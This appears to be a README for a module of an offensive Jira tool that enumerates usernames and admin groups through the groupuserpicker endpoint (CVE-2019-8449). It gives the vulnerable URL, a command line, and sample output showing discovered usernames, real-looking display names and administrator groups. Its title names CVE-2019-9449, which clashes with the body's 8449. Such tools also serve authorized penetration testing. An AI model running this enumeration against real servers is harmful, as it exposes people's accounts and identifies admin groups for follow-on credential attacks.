# CVE-2019-9449 Brute Force 

This threaded module guesses usernames against the url below via CVE-2019-8449

module name: `cve_2019_8449_brute`

url: `rest/api/latest/groupuserpicker?query={username}&maxResults=50000&showAvatar=true`

```
python3 j-pwn.py --single http://JIRASRVER --module cve_2019_8449_brute --dict ../jira.users.txt
     
[INFO] Running module cve_2019_8449_brute with dictionary ../jira.users.txt
INFO: Total usernames to check: 43
+ Valid username found: pkaushik
    - HTML: Purusottam Kaushik (<strong>pkaushik</strong>)
    - Display Name: Purusottam Kaushik
+ Valid username found: credmon
    - HTML: Leah Albino (<strong>credmon</strong>)
    - Display Name: Leah Albino
INFO: Groups matching 'admin':
    - Group Name: administrators
    - Group Name: system-administrators
...
+ Vulnerabilities Found:
+ [CVE-2019-8449 | Username Enumeration] Valid username found: pkaushik
+ [CVE-2019-8449 | Username Enumeration] Valid username found: credmon
+ [CVE-2019-8449 | Username Enumeration] Valid Group Name found: administrators
+ [CVE-2019-8449 | Username Enumeration] Valid Group Name found: system-administrators
```

Notes:

The module prints some status so you can see what's happening
You can set verbose = True in the module code if you want to see each request being made